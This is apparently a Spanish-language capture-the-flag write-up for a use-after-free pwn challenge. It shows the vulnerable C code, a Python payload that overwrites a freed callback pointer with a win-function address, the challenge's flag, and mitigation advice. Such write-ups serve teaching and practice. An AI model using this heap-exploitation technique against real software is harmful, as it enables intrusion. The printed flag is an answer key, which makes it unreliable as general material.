# Use After Free

- **Categoría:** Pwn — 200 pts
- **Autor:** emanuelle
- **Servicio:** `nc chals.tropicalhunters.com 9003`
- **Flag:** `TH{6ecqllFn2b105wWhVh5jmxq2}`

## Vulnerabilidad

El programa reserva un objeto de 40 bytes y guarda su callback de entrega en el desplazamiento `0x20`. Lo libera, reserva otro bloque del mismo tamaño y conserva el puntero original:

```c
obj = malloc(0x28);
obj->deliver = normal_delivery;
free(obj);
replacement = malloc(0x28);
read(0, replacement, 0x28);
obj->deliver(); // uso después de free
```

El asignador reutiliza el bloque recién liberado para `replacement`, por lo que los bytes controlados sobrescriben el callback que se invoca a través del puntero colgante.

## Explotación

La función ganadora está en `0x401291`. El callback está después de 32 bytes de datos, por lo que el payload es:

```python
from struct import pack
payload = b"A" * 0x20 + pack("<Q", 0x401291)
```

Los últimos ocho bytes reemplazan el puntero a `normal_delivery` por `win()`, que llama a `print_flag`.

## Mitigación

Después de `free`, cualquier puntero que pueda reutilizarse debe invalidarse (`obj = NULL`) y no debe volver a desreferenciarse. En diseños con callbacks, separar los datos controlables del usuario de los punteros de función reduce de forma importante el impacto de una reutilización de heap.
